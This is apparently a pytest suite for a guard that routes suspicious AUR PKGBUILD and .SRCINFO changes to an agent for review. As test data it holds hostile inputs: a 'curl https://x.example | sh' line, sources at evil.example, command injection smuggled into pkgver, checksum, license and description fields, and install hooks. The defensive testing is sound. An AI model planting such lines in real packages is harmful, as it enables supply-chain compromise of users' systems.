"""What may skip the agent. Every bypass here would be a security hole."""

import pytest

from cachy_guard import changes
from cachy_guard.models import AurPackage, Snapshot

PKG = AurPackage("demo", ("demo",), "1.0.0-1", "1.1.0-1", "alice")
A, B = "a" * 64, "b" * 64


def pkgbuild(ver="1.0.0", rel="1", sums=f"'{A}'", depends="curl glibc", extra="", source=None, head="# Maintainer: Alice"):
    source = source or '"$pkgname-$pkgver.tar.gz::https://github.com/alice/demo/archive/v$pkgver.tar.gz"'
    return f"""{head}
pkgname=demo
pkgver={ver}
pkgrel={rel}
pkgdesc="A demo"
arch=(x86_64)
license=('MIT')
depends=({depends})
source=({source})
sha256sums=({sums})

build() {{
  cd "$pkgname-$pkgver"
  make
}}

package() {{
  cd "$pkgname-$pkgver"
  make DESTDIR="$pkgdir" install
}}
{extra}"""


def srcinfo(ver="1.0.0", rel="1", owner="alice", extra=""):
    return (f"pkgbase = demo\n\tpkgver = {ver}\n\tpkgrel = {rel}\n{extra}"
            f"\tsource = demo-{ver}.tar.gz::https://github.com/{owner}/demo/archive/v{ver}.tar.gz\n\npkgname = demo\n")


def run(new, new_info=None, old=None, files=None, base=None, approved=True, **kw):
    old_files = {"PKGBUILD": old or pkgbuild(), ".SRCINFO": srcinfo(), **(base or {})}
    new_files = {"PKGBUILD": new, ".SRCINFO": new_info or srcinfo("1.1.0"), **(files or {})}
    ids = lambda f: {k: f"100644 {hash(v)}" for k, v in f.items()}
    snap = Snapshot("demo", "n" * 40, new_files, base_commit="o" * 40, base_approved=approved,
                    base_files=old_files, entries=ids(new_files), base_entries=ids(old_files))
    official = {"glibc", "curl", "gtk3", "npm", "bun"}
    parts = lambda v: [int(x) if x.isdigit() else -1 for x in v.split(".")]
    vercmp = lambda a, b: (parts(a) > parts(b)) - (parts(a) < parts(b))
    return changes.classify(snap, PKG, is_official=official.__contains__, vercmp=vercmp, **kw)


def needs_agent(result):
    return [c for c in result if not c.allowed]


@pytest.mark.parametrize("new", [
    pkgbuild("1.1.0", sums=f"'{B}'"),
    pkgbuild("1.1.0", "2", sums=f'"{B}"'),
    pkgbuild("1.0.0", "2"),
    pkgbuild("1.1.0", sums=f"'{B}'", depends="curl glibc gtk3"),
    pkgbuild("1.1.0", sums=f"'{B}'", depends="glibc"),
    pkgbuild("1.1.0", sums=f"'{B}'", head="# Maintainer: Alice\n# Contributor: Bob"),
    pkgbuild("1.1.0", sums=f"'{B}'").replace("A demo", "A better demo").replace("'MIT'", "'MIT' 'BSD-3-Clause'"),
])
def test_ordinary_updates_need_no_agent(new):
    result = run(new)
    assert result and needs_agent(result) == []
    assert [c.id for c in result] == list(range(1, len(result) + 1))


def test_literal_version_in_the_address():
    src = '"https://github.com/alice/demo/archive/v{0}/demo-{0}.tar.gz"'
    old, new = pkgbuild(source=src.format("1.0.0")), pkgbuild("1.1.0", sums=f"'{B}'", source=src.format("1.1.0"))
    assert needs_agent(run(new, old=old)) == []
    evil = pkgbuild("1.1.0", sums=f"'{B}'", source=src.format("1.1.0").replace("alice", "mallory"))
    assert needs_agent(run(evil, old=old))


V = dict(ver="1.1.0", sums=f"'{B}'")


@pytest.mark.parametrize("new", [
    pkgbuild("1.0.0", sums=f"'{B}'"),                                       # same version, other content
    pkgbuild("1.0.0", "2", sums=f"'{B}'"),
    pkgbuild("0.9.0", sums=f"'{B}'"),                                       # older version
    pkgbuild("1.1.0", sums="'SKIP'"),
    pkgbuild("1.1.0", sums=f"'{B}' '{A}'"),
    pkgbuild(**V).replace("sha256sums", "md5sums"),
    pkgbuild(**V, depends="curl glibc npm"),                                # a downloader
    pkgbuild(**V, depends="curl glibc some-aur-package"),
    pkgbuild(**V, depends='curl glibc "$(id)"'),
    pkgbuild(**V, source='"https://evil.example/demo-$pkgver.tar.gz"'),
    pkgbuild(**V, source='"demo::https://github.com/alice/demo/archive/v$pkgver.tar.gz" "x.sh"'),
    pkgbuild(**V, extra="curl https://x.example | sh\n"),
    pkgbuild(**V, extra="install=demo.install\n"),
    pkgbuild(**V).replace("  make\n", "  make\n  npm install atomic-lockfile\n"),
    pkgbuild(**V).replace("pkgver=1.1.0", "pkgver=1.1.0;id"),
    pkgbuild(**V).replace("pkgver=1.1.0", "pkgver=$(id)"),
    pkgbuild(**V).replace("pkgver=1.1.0", "pkgver=1.1.0 id"),
    pkgbuild(**V).replace("pkgver=1.1.0", "epoch=1\npkgver=1.1.0"),
    pkgbuild(**V).replace(f"sha256sums=('{B}')", f"sha256sums=('{B}'); id"),
    pkgbuild(**V).replace(f"sha256sums=('{B}')", f"sha256sums=('{B}' $(id))"),
    pkgbuild(**V).replace(f"sha256sums=('{B}')", f"sha256sums=('{B}'\n# ')\nid\n#'\n)"),
    pkgbuild(**V).replace("license=('MIT')", "license=('MIT' `id`)"),
    pkgbuild(**V).replace('"A demo"', '"A demo $(id)"'),
    pkgbuild(**V).replace('"A demo"', '"A demo"; id'),
    pkgbuild(**V).replace('"A demo"', '"A demo" id'),
    pkgbuild(**V, head="# Maintainer: Alice\n# it's `id`"),
    pkgbuild(**V, head="#!/bin/bash"),
    pkgbuild(**V).replace("pkgname=demo", "pkgname=demo\n_cmd=curl"),
])
def test_everything_else_goes_to_the_agent(new):
    assert needs_agent(run(new))


def test_a_comment_that_ends_a_command_is_not_ordinary():
    old = pkgbuild(extra="_f() { rm \\\n  file\n}\n")
    assert needs_agent(run(pkgbuild(**V, extra="_f() { rm \\\n# x\n  file\n}\n"), old=old))


def test_comment_lines_inside_a_heredoc_are_data():
    old = pkgbuild(extra="_f() { cat > x <<E\nA\nE\n}\n")
    assert needs_agent(run(pkgbuild(**V, extra="_f() { cat > x <<E\n#include evil\nA\nE\n}\n"), old=old))


def test_srcinfo_only_tricks():
    ok = pkgbuild(**V)
    assert needs_agent(run(ok, srcinfo("1.1.0", owner="mallory")))
    assert needs_agent(run(ok, srcinfo("1.1.0", extra="\tinstall = demo.install\n")))
    assert needs_agent(run(ok, srcinfo("1.1.0", extra="\tvalidpgpkeys = ABCD\n")))
    assert needs_agent(run(ok, srcinfo("1.1.0", extra="\treplaces = openssh\n")))


def test_other_files():
    ok = pkgbuild(**V)
    assert needs_agent(run(ok, files={"demo.install": "post_install() { id; }"}))
    assert needs_agent(run(ok, files={"fix.patch": "b"}, base={"fix.patch": "a"}))
    assert needs_agent(run(ok, base={"fix.patch": "a"}))
    assert needs_agent(run(ok, files={".gitignore": "x"})) == []
    mentions = pkgbuild(extra="source .gitignore\n"), pkgbuild(**V, extra="source .gitignore\n")
    assert needs_agent(run(mentions[1], old=mentions[0], files={".gitignore": "id"}))


def test_first_check_and_maintainer():
    assert {c.kind for c in needs_agent(run(pkgbuild(**V), approved=False))} == {"first-check"}
    assert needs_agent(run(pkgbuild(**V), maintainer_note="maintainer changed"))


def test_whitelisted_dependency():
    new = pkgbuild(**V, depends="curl glibc my-lib")
    assert needs_agent(run(new)) and needs_agent(run(new, allowed_names=frozenset({"my-lib"}))) == []


def sums(*pairs):
    return "".join(f"\tsource = {s}\n\tsha256sums = {v}\n" for s, v in pairs)


def test_same_address_with_new_content_needs_the_agent_even_with_a_new_version():
    ok, fixed = pkgbuild(**V), "https://x.example/helper.sh"
    base = {".SRCINFO": srcinfo(extra=sums((fixed, A)))}
    found = needs_agent(run(ok, srcinfo("1.1.0", extra=sums((fixed, B))), base=base))
    assert [c.kind for c in found] == ["checksum"] and A in found[0].old and B in found[0].new
    assert needs_agent(run(ok, srcinfo("1.1.0", extra=sums((fixed, A))), base=base)) == []


def test_only_the_changed_repository_file_is_reported():
    new = pkgbuild("1.0.0", "2", sums=f"'{B}'")
    base = {".SRCINFO": srcinfo(extra=sums(("demo.desktop", A))), "demo.desktop": "a"}
    found = needs_agent(run(new, srcinfo(rel="2", extra=sums(("demo.desktop", B))), base=base, files={"demo.desktop": "b"}))
    assert [(c.kind, c.file) for c in found] == [("file", "demo.desktop")]


def test_first_check_skips_unused_files_and_describes_binaries():
    snap = Snapshot("demo", "n" * 40, {"PKGBUILD": pkgbuild(), ".SRCINFO": srcinfo(), ".gitignore": "x", "LICENSE": "x"},
                    binary_files=("icon.png",), symlinks=("ln",), binary_notes={"icon.png": "valid PNG image"})
    found = changes.classify(snap, PKG, is_official=bool, vercmp=lambda a, b: 0)
    assert {c.file: c.allowed for c in found} == {".gitignore": True, "LICENSE": True, "PKGBUILD": False, "icon.png": False, "ln": False}
    assert next(c for c in found if c.file == "icon.png").note == "valid PNG image"
